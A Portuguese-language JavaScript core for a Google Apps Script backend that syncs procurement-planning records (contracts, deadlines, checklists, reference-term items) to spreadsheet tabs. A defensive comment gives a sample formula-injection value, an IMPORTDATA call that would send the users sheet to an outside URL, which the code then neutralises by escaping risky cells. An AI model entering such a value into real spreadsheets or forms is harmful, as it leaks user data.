// Núcleo do backend (JavaScript puro, sem APIs do Google).
// Roda no Google Apps Script e também nos testes automáticos do app (Node).
//
// Cada entidade é uma aba da planilha: cabeçalho na linha 1, um registro por linha.
// A última coluna (_recebido_em) marca quando o servidor recebeu a versão — é o que
// permite a cada aparelho baixar "só o que mudou desde a última vez".

const VERSAO_API = 1;

// Tipos: s = texto, s? = texto ou vazio (null), n = número, b = sim/não, j = lista/objeto (JSON)
// Campos novos entram SEMPRE no fim da lista (antes de _recebido_em): migrarColunasNovas() (configurar.js) abre a coluna.
const ESQUEMA = {
  // ► Nova entidade: acrescente aqui (mesmos campos do tipo em app/src/dominio/tipos.ts).
  itens: {
    aba: 'ITENS',
    campos: [
      ['id', 's'], ['titulo', 's'], ['descricao', 's'], ['data', 's?'], ['hora', 's?'], ['status', 's'],
      ['criado_em', 's'], ['atualizado_em', 's'],
    ],
  },
  // ---- Módulo 1: Plano de Contratações (PNCP). Gravadas SÓ pelo backend (pncp.js); o app só lê. ----
  contratacoes: {
    aba: 'Contratacoes',
    somenteServidor: true,
    campos: [
      ['id', 's'], ['pgc', 's'], ['ano', 'n'], ['objeto', 's'], ['categoria', 's'], ['valor_estimado', 'n'],
      ['previsao_inicio', 's?'], ['qtd_itens', 'n'], ['situacao_pncp', 's'],
      ['pca_status', 's'], ['pca_ud', 's'], ['pca_integrante', 's'], ['pca_processo', 's'], ['pca_modalidade', 's'], ['pca_id', 's'],
      ['criado_em', 's'], ['atualizado_em', 's'],
      // 09/12/2026: várias demandas no mesmo PGC (partes_nucleo.js) — código da original; '' = veio do PNCP
      ['parte_de', 's'],
    ],
  },
  pncp_itens: {
    aba: 'PNCP_Itens',
    somenteServidor: true,
    campos: [
      ['id', 's'], ['contratacao', 's'], ['ano', 'n'], ['numero_item', 'n'], ['descricao', 's'], ['classificacao', 's'],
      ['categoria_pncp', 's'], ['quantidade', 'n'], ['valor_unitario', 'n'], ['valor_total', 'n'], ['data_desejada', 's?'],
      ['situacao', 's'], ['criado_em', 's'], ['atualizado_em', 's'],
    ],
  },
  historico: {
    aba: 'Historico',
    somenteServidor: true,
    campos: [
      ['id', 's'], ['contratacao', 's'], ['data', 's'], ['tipo', 's'], ['campo', 's'], ['de', 's'], ['para', 's'],
      ['criado_em', 's'], ['atualizado_em', 's'],
    ],
  },
  sincronizacoes: {
    aba: 'Sincronizacoes',
    somenteServidor: true,
    campos: [
      ['id', 's'], ['inicio', 's'], ['fim', 's'], ['origem', 's'], ['resultado', 's'], ['resumo', 's'], ['detalhes', 's'],
      ['criado_em', 's'], ['atualizado_em', 's'],
    ],
  },
  // ---- Tela da Coordenação: dados de trabalho da CCA (o app grava). id = código da contratação. ----
  fichas: {
    aba: 'Fichas',
    campos: [
      ['id', 's'], ['ano', 'n'], ['prioridade', 'n'], ['ordem', 'n'], ['status', 's'], ['modalidade', 's'],
      ['integrante_titular', 's'], ['integrante_suplente', 's'], ['ud', 's'], ['processo_origem', 's'],
      ['processo_contratacao', 's'], ['valor_pesquisa', 'n'], ['valor_homologado', 'n'],
      ['criado_em', 's'], ['atualizado_em', 's'],
      // Campo novo (02/12/2026): número do DFD no PGC ("37/2026"); CCA e DAPC preenchem
      ['numero_dfd', 's'],
    ],
  },
  // Link do SEI (pesquisa pública) de cada contratação — aba própria, separada das Fichas (a "Cópia do PCA"
  // reescreve as fichas e não pode apagar os links). id = código da contratação. O app grava só o link;
  // o resultado do teste (teste_*) é gravado pelo servidor (sei.js). Sem texto de andamentos (LGPD).
  sei: {
    aba: 'SEI',
    campos: [
      ['id', 's'], ['ano', 'n'], ['link', 's'], ['teste_em', 's'], ['teste_resultado', 's'], ['teste_processo', 's'],
      ['teste_detalhe', 's'], ['criado_em', 's'], ['atualizado_em', 's'],
    ],
  },
  // Última leitura da lista de documentos do SEI (botão "Conferir no SEI"; gravada só pelo servidor). docs = só as pistas
  // reconhecidas (pista, número, data, unidade, parâmetros do link) — nunca o texto da página (LGPD). link = o link lido.
  sei_leituras: {
    aba: 'SEI_Leituras',
    somenteServidor: true,
    campos: [
      ['id', 's'], ['ano', 'n'], ['link', 's'], ['lido_em', 's'], ['lido_por', 's'], ['tipo_processo', 's'], ['total', 'n'], ['lidos', 'n'],
      ['docs', 'j'], ['criado_em', 's'], ['atualizado_em', 's'],
      // Campos novos (02/12/2026): documentos sem link público e os não reconhecidos ("Escolher documento do SEI")
      ['sem_link', 'n'], ['outros', 'j'],
    ],
  },
  // ---- Tela Prazos (prazos_nucleo.js): gravadas só pelo servidor, pela ação "prazo". ----
  // linha: 1 por enquanto; permite uma segunda linha da mesma demanda (itens fracassados, em aberto — seção 5.10).
  prazos: {
    aba: 'Prazos',
    somenteServidor: true,
    campos: [
      ['id', 's'], ['contratacao', 's'], ['ano', 'n'], ['linha', 'n'], ['ato', 's'], ['descricao', 's'], ['inicio', 's'],
      ['prorrogado_para', 's'], ['entregue_em', 's'], ['justificativa', 's'], ['situacao', 's'],
      ['criado_em', 's'], ['atualizado_em', 's'],
    ],
  },
  prazos_historico: {
    aba: 'Prazos_Historico',
    somenteServidor: true,
    campos: [
      ['id', 's'], ['contratacao', 's'], ['prazo', 's'], ['ato', 's'], ['data', 's'], ['usuario', 's'], ['tipo', 's'],
      ['de', 's'], ['para', 's'], ['motivo', 's'], ['criado_em', 's'], ['atualizado_em', 's'],
    ],
  },
  prazos_acoes: {
    aba: 'Prazos_Acoes',
    somenteServidor: true,
    campos: [['id', 's'], ['ano', 'n'], ['acao', 's'], ['usuario', 's'], ['criado_em', 's'], ['atualizado_em', 's']],
  },
  feriados: {
    aba: 'Feriados',
    somenteServidor: true,
    campos: [['id', 's'], ['nome', 's'], ['situacao', 's'], ['usuario', 's'], ['criado_em', 's'], ['atualizado_em', 's']],
  },
  // ---- Linha de produção (linha_nucleo.js): gravadas só pelo servidor, pela ação "linha". id = contratação#linha. ----
  linhas: {
    aba: 'Linha_Producao',
    somenteServidor: true,
    campos: [
      ['id', 's'], ['contratacao', 's'], ['ano', 'n'], ['linha', 'n'], ['caminho', 's'], ['etapa', 'n'], ['desde', 's'],
      ['itens', 'j'], ['aguardando_limite', 'b'], ['criado_em', 's'], ['atualizado_em', 's'],
    ],
  },
  linha_historico: {
    aba: 'Linha_Historico',
    somenteServidor: true,
    campos: [
      ['id', 's'], ['contratacao', 's'], ['linha', 'n'], ['data', 's'], ['usuario', 's'], ['tipo', 's'], ['etapa_de', 'n'],
      ['etapa_para', 'n'], ['dia', 's'], ['item', 's'], ['de', 's'], ['para', 's'], ['motivo', 's'],
      ['criado_em', 's'], ['atualizado_em', 's'],
    ],
  },
  // Dados da DAPC que não são da ficha (aba própria: a "Cópia do PCA" reescreve as fichas). id = código da contratação.
  // Gravados só pelo servidor, pela ação "linha" (dados_dapc).
  dapc: {
    aba: 'DAPC',
    somenteServidor: true,
    campos: [['id', 's'], ['ano', 'n'], ['sintese', 's'], ['usuario', 's'], ['criado_em', 's'], ['atualizado_em', 's']],
  },
  // Versões anteriores dos registros do histórico da linha (editados ou retirados). Nada se perde.
  linha_edicoes: {
    aba: 'Linha_Edicoes',
    somenteServidor: true,
    campos: [
      ['id', 's'], ['contratacao', 's'], ['historico', 's'], ['acao', 's'], ['data', 's'], ['usuario', 's'], ['dia_antes', 's'],
      ['motivo_antes', 's'], ['dia', 's'], ['motivo', 's'], ['justificativa', 's'], ['criado_em', 's'], ['atualizado_em', 's'],
    ],
  },
  // "Atualizar pelo PCA": diferenças em que a Coordenação preferiu o valor daqui (id = contratação|campo). Só o servidor grava.
  pca_mantidos: {
    aba: 'PCA_Mantidos',
    somenteServidor: true,
    campos: [['id', 's'], ['valor_pca', 's'], ['usuario', 's'], ['criado_em', 's'], ['atualizado_em', 's']],
  },
  // Tela Cadastros: unidades, modalidades e, desde 11/12/2026, os documentos e marcos (tipo item_linha, id "item:chave") e os
  // caminhos (tipo caminho_linha, id "caminho:chave") da Linha de produção. Gravados só pelo servidor, pela ação "cadastro".
  // caminhos: só nas modalidades. dados: só nos itens e caminhos.
  cadastros: {
    aba: 'Cadastros',
    somenteServidor: true,
    campos: [
      ['id', 's'], ['tipo', 's'], ['nome', 's'], ['descricao', 's'], ['caminhos', 'j'], ['situacao', 's'], ['usuario', 's'],
      ['criado_em', 's'], ['atualizado_em', 's'],
      // 11/12/2026: roteiros da Linha de produção (tipos item_linha e caminho_linha; linha_nucleo.js, aplicarCatalogoLinha)
      ['dados', 'j'],
    ],
  },
  // Listas de opções: modalidades e unidades vêm do cadastro (antes dele, do PCA atual); integrantes, dos usuários. Só o servidor grava.
  opcoes: {
    aba: 'Opcoes',
    somenteServidor: true,
    campos: [['id', 's'], ['valores', 'j'], ['criado_em', 's'], ['atualizado_em', 's']],
  },
  // F10 (03/12/2026): equipe de planejamento da demanda (Demandante, Técnico, Requisitante; titulares e suplentes).
  // 10/12/2026: também "administrativo", para pessoas de fora da CCA.
  // O integrante Administrativo continua na ficha (integrante_titular / integrante_suplente). Só o servidor grava,
  // pela ação "linha" (equipe_incluir, equipe_retirar). Ninguém é apagado: quem sai fica com situacao "retirado".
  equipes: {
    aba: 'Equipes',
    somenteServidor: true,
    campos: [
      ['id', 's'], ['contratacao', 's'], ['papel', 's'], ['funcao', 's'], ['pessoa', 's'], ['situacao', 's'], ['usuario', 's'],
      ['criado_em', 's'], ['atualizado_em', 's'],
    ],
  },
  // CheckList da DAPC (03/12/2026): uma lista por demanda (id = código da contratação). Só o servidor grava, pela ação
  // "checklist" (checklist_nucleo.js). documento: a cópia congelada na conclusão (o futuro PDF sai dela).
  checklists: {
    aba: 'Checklists',
    somenteServidor: true,
    campos: [
      ['id', 's'], ['ano', 'n'], ['situacao', 's'], ['tipo', 's'], ['contrato', 's'], ['natureza_tic', 's'], ['respostas', 'j'],
      ['observacoes', 's'], ['historico', 'j'], ['concluido_por', 's'], ['papel_conclusao', 's'], ['concluido_em', 's'],
      ['documento', 'j'], ['criado_em', 's'], ['atualizado_em', 's'],
    ],
  },
  // Virada do ano (07/12/2026, virada_nucleo.js): as anotações de cada demanda (id = código; tipo "demanda") e as viradas feitas
  // (id = "ano|AAAA"; tipo "ano"). decisao: levar | nao_continuar | '' (desfeita). Só o servidor grava, pela ação "virada".
  viradas: {
    aba: 'Viradas',
    somenteServidor: true,
    campos: [
      ['id', 's'], ['tipo', 's'], ['ano', 'n'], ['destino', 's'], ['decisao', 's'], ['usuario', 's'], ['feita_em', 's'], ['detalhe', 's'],
      ['criado_em', 's'], ['atualizado_em', 's'],
    ],
  },
  // Relatórios da DAPC (09/12/2026, relatorios_dapc_nucleo.js): o Relatório Mensal congelado (id = mês "AAAA-MM"). dados = o
  // relatório (JSON, no formato do sistema antigo); origem "pca" = trazido do PCA antigo. Só o servidor grava ("relatorio_dapc").
  relatorios_dapc: {
    aba: 'Relatorios_DAPC',
    somenteServidor: true,
    campos: [
      ['id', 's'], ['mes', 's'], ['dados', 'j'], ['origem', 's'], ['congelado_por', 's'], ['congelado_em', 's'], ['corrigido_por', 's'],
      ['corrigido_em', 's'], ['criado_em', 's'], ['atualizado_em', 's'],
    ],
  },
  // F20 (14/12/2026, itens_tr_nucleo.js): itens do Termo de Referência. Uma lista por demanda (id = código), com o link pessoal
  // do demandante (só o hash da chave), e um registro por item. Só o servidor grava ("itens_tr" e "publico_tr").
  listas_tr: {
    aba: 'Listas_TR',
    somenteServidor: true,
    campos: [
      ['id', 's'], ['ano', 'n'], ['situacao', 's'], ['observacao', 's'], ['enviada_por', 's'], ['enviada_em', 's'], ['validada_por', 's'],
      ['validada_em', 's'], ['link_hash', 's'], ['link_pessoa', 's'], ['link_validade', 's'], ['link_por', 's'], ['link_em', 's'],
      ['criado_em', 's'], ['atualizado_em', 's'],
    ],
  },
  itens_tr: {
    aba: 'Itens_TR',
    somenteServidor: true,
    campos: [
      ['id', 's'], ['contratacao', 's'], ['ordem', 'n'], ['grupo', 's'], ['tipo', 's'], ['codigo', 's'], ['descricao_oficial', 's'],
      ['descricao', 's'], ['unidade', 's'], ['quantidade', 'n'], ['valor_unitario', 'n'], ['ncm', 's'], ['margem', 's'], ['catalogo', 's'],
      ['situacao', 's'], ['correcao', 's'], ['observacao', 's'], ['criado_por', 's'], ['alterado_por', 's'], ['criado_em', 's'], ['atualizado_em', 's'],
    ],
  },
  itens_tr_historico: {
    aba: 'Itens_TR_Historico',
    somenteServidor: true,
    campos: [
      ['id', 's'], ['contratacao', 's'], ['item', 's'], ['data', 's'], ['usuario', 's'], ['acao', 's'], ['detalhe', 's'],
      ['criado_em', 's'], ['atualizado_em', 's'],
    ],
  },
};

const COLUNA_RECEBIDO = '_recebido_em';

/* ---------------- Proteção contra fórmulas na planilha (revisão de segurança, 27/11/2026) ----------------
   Um texto que começa com = + - @ seria lido pela planilha como FÓRMULA (ex.: um "usuário" digitado no login
   como =IMPORTDATA("https://…"&Usuarios!H2) mandaria dados para fora quando a planilha fosse aberta).
   Toda célula gravada passa por celulaSegura (apóstrofo na frente = texto puro); toda célula lida passa por
   celulaLida (tira o apóstrofo, se a planilha o devolver). */
const INICIO_PERIGOSO = /^[=+\-@\t\r]/;

function celulaSegura(valor) {
  return typeof valor === 'string' && INICIO_PERIGOSO.test(valor) ? "'" + valor : valor;
}

function celulaLida(valor) {
  return typeof valor === 'string' && valor.charAt(0) === "'" && INICIO_PERIGOSO.test(valor.slice(1)) ? valor.slice(1) : valor;
}

/** Linhas prontas para setValues (cada célula protegida). */
function linhasSeguras(linhas) {
  return linhas.map((l) => l.map(celulaSegura));
}

/** Linhas lidas com getDisplayValues (cada célula desprotegida). */
function linhasLidas(linhas) {
  return linhas.map((l) => l.map(celulaLida));
}

/** Posição (0 = primeira) de um campo na aba da entidade. */
function colunaDe(entidade, campo) {
  const campos = ESQUEMA[entidade].campos;
  for (let i = 0; i < campos.length; i++) if (campos[i][0] === campo) return i;
  return -1;
}

function cabecalho(entidade) {
  return ESQUEMA[entidade].campos.map(function (c) { return c[0]; }).concat([COLUNA_RECEBIDO]);
}

/** Registro do app → linha da planilha (tudo como texto, para a planilha não "converter" datas). */
function registroParaLinha(entidade, registro, recebidoEm) {
  const linha = ESQUEMA[entidade].campos.map(function (c) {
    const valor = registro[c[0]];
    if (valor === null || valor === undefined) return '';
    if (c[1] === 'j') return JSON.stringify(valor);
    if (c[1] === 'b') return valor ? 'SIM' : 'NÃO';
    return String(valor);
  });
  linha.push(recebidoEm);
  return linha;
}

/** Linha da planilha → registro do app. */
function linhaParaRegistro(entidade, linha) {
  const registro = {};
  ESQUEMA[entidade].campos.forEach(function (c, i) {
    const bruto = linha[i];
    const texto = bruto === null || bruto === undefined ? '' : String(bruto);
    switch (c[1]) {
      case 's?': registro[c[0]] = texto === '' ? null : texto; break;
      case 'n': registro[c[0]] = texto === '' ? 0 : Number(texto); break;
      case 'b': registro[c[0]] = texto === 'SIM' || texto === 'TRUE' || texto === 'true' || bruto === true; break;
      case 'j':
        try { registro[c[0]] = texto ? JSON.parse(texto) : []; } catch (e) { registro[c[0]] = []; }
        break;
      default: registro[c[0]] = texto;
    }
  });
  return registro;
}

/**
 * Aplica as operações enviadas por um aparelho.
 * tabelas[entidade] = { linhas(): valores[][] (sem cabeçalho), atualizar(i, valores), anexar(valores) }
 * Regra: uma versão mais antiga (atualizado_em menor) nunca sobrescreve uma mais nova.
 * filtro(entidade, novo, existente|null) → {registro} | {erro}: permissões de quem enviou (acesso_nucleo.js).
 *   Se o registro gravado difere do enviado, o resultado leva "ajustado" (o aparelho troca a sua cópia);
 *   se é recusado, leva "negado" e "atual" (a versão do servidor, ou null), para o aparelho desfazer.
 */
function aplicarOperacoes(tabelas, operacoes, agora, filtro) {
  const indices = {};
  const resultados = [];
  const log = [];

  operacoes.forEach(function (op) {
    const r = { id: op.id, ok: true };
    try {
      if (!ESQUEMA[op.entidade]) throw new Error('Entidade desconhecida: ' + op.entidade);
      if (ESQUEMA[op.entidade].somenteServidor) throw new Error('Estes dados vêm do PNCP e não podem ser alterados pelo app');
      let reg = op.payload;
      if (!reg || reg.id !== op.registro_id) throw new Error('Registro inválido');
      const tabela = tabelas[op.entidade];

      if (!indices[op.entidade]) {
        indices[op.entidade] = {};
        tabela.linhas().forEach(function (l, i) { indices[op.entidade][String(l[0])] = i; });
      }
      const idx = indices[op.entidade][reg.id];
      const colAtualizado = colunaDe(op.entidade, 'atualizado_em');
      if (filtro) {
        const existenteReg = idx !== undefined ? linhaParaRegistro(op.entidade, tabela.linhas()[idx]) : null;
        const f = filtro(op.entidade, reg, existenteReg);
        if (f.erro) {
          r.negado = true;
          r.atual = existenteReg;
          throw new Error(f.erro);
        }
        if (JSON.stringify(registroParaLinha(op.entidade, f.registro, '')) !== JSON.stringify(registroParaLinha(op.entidade, reg, ''))) r.ajustado = f.registro;
        reg = f.registro;
      }

      if (idx !== undefined) {
        const existente = tabela.linhas()[idx];
        if (String(existente[colAtualizado]) > String(reg.atualizado_em)) {
          r.ignorado = true; // o servidor já tem uma versão mais nova
        } else {
          tabela.atualizar(idx, registroParaLinha(op.entidade, reg, agora));
        }
      } else {
        tabela.anexar(registroParaLinha(op.entidade, reg, agora));
        indices[op.entidade][reg.id] = tabela.linhas().length - 1;
      }
    } catch (e) {
      r.ok = false;
      r.erro = String(e && e.message ? e.message : e);
    }
    resultados.push(r);
    log.push([agora, op.entidade, op.registro_id, op.operacao, r.ok ? (r.ignorado ? 'ignorado' : 'ok') : 'erro', r.erro || '']);
  });

  return { resultados: resultados, log: log };
}

/**
 * Registros recebidos pelo servidor depois do cursor (todos, se cursor vazio).
 * semMudanca(entidade, cursor) (opcional, 09/12/2026): true quando se sabe que a aba não mudou depois do cursor; aí ela
 * nem é lida (abrir cada aba custa caro no Apps Script).
 */
function alteracoesDesde(tabelas, cursor, semMudanca) {
  const dados = {};
  Object.keys(ESQUEMA).forEach(function (entidade) {
    if (cursor && semMudanca && semMudanca(entidade, cursor)) {
      dados[entidade] = [];
      return;
    }
    const col = ESQUEMA[entidade].campos.length; // coluna _recebido_em
    dados[entidade] = tabelas[entidade]
      .linhas()
      .filter(function (l) { return l[0] !== '' && (!cursor || String(l[col]) > cursor); })
      .map(function (l) { return linhaParaRegistro(entidade, l); });
  });
  return dados;
}

/** Processa uma requisição já autenticada (filtro = permissões de quem enviou; sem filtro, grava tudo). */
const MAX_OPERACOES = 200; // o app envia lotes de 50

function processar(tabelas, req, agora, filtro, semMudanca) {
  if (req.acao === 'ping') return { ok: true, versao: VERSAO_API, agora: agora };
  if (req.acao === 'sincronizar') {
    if ((req.operacoes || []).length > MAX_OPERACOES) return { ok: false, erro: 'Lote grande demais.', codigo: 400 };
    const aplicado = aplicarOperacoes(tabelas, req.operacoes || [], agora, filtro);
    return {
      ok: true,
      versao: VERSAO_API,
      resultados: aplicado.resultados,
      log: aplicado.log,
      dados: alteracoesDesde(tabelas, req.cursor || null, semMudanca),
      cursor: agora,
    };
  }
  return { ok: false, erro: 'Ação desconhecida: ' + req.acao };
}

/** Tabelas → leitura e gravação por registro (usado pelas ações do servidor, como a "prazo"). */
function bancoDeTabelas(tabelas, agora) {
  return {
    listar: function (entidade) {
      return tabelas[entidade].linhas()
        .filter(function (l) { return String(l[0]) !== ''; })
        .map(function (l) { return linhaParaRegistro(entidade, l); });
    },
    gravar: function (entidade, registro) {
      const tabela = tabelas[entidade];
      const linhas = tabela.linhas();
      const valores = registroParaLinha(entidade, registro, agora);
      for (let i = 0; i < linhas.length; i++) {
        if (String(linhas[i][0]) === String(registro.id)) return tabela.atualizar(i, valores);
      }
      tabela.anexar(valores);
    },
  };
}

/**
 * Linhas gravadas num pedido → { entidade: [registros] }, no formato da sincronização (alteracoesDesde). Se a mesma
 * linha foi gravada mais de uma vez, vale a última. F09 (03/12/2026): a resposta leva o que mudou, e o app mostra na
 * hora, sem uma segunda ida ao servidor.
 */
function registrosGravados(gravados) {
  const porChave = {};
  const ordem = [];
  (gravados || []).forEach(function (g) {
    const chave = g.entidade + '\u0000' + g.valores[0];
    if (!porChave[chave]) ordem.push(chave);
    porChave[chave] = g;
  });
  const dados = {};
  ordem.forEach(function (chave) {
    const g = porChave[chave];
    if (!dados[g.entidade]) dados[g.entidade] = [];
    dados[g.entidade].push(linhaParaRegistro(g.entidade, g.valores));
  });
  return dados;
}

/** Tabela em memória (para testes e simulação). */
function tabelaEmMemoria() {
  const linhas = [];
  return {
    linhas: function () { return linhas; },
    atualizar: function (i, valores) { linhas[i] = valores; },
    anexar: function (valores) { linhas.push(valores); },
  };
}

if (typeof module !== 'undefined') {
  module.exports = {
    VERSAO_API: VERSAO_API,
    ESQUEMA: ESQUEMA,
    cabecalho: cabecalho,
    registroParaLinha: registroParaLinha,
    linhaParaRegistro: linhaParaRegistro,
    aplicarOperacoes: aplicarOperacoes,
    alteracoesDesde: alteracoesDesde,
    processar: processar,
    tabelaEmMemoria: tabelaEmMemoria,
    bancoDeTabelas: bancoDeTabelas,
    registrosGravados: registrosGravados,
    celulaSegura: celulaSegura,
    celulaLida: celulaLida,
    linhasSeguras: linhasSeguras,
    linhasLidas: linhasLidas,
  };
}
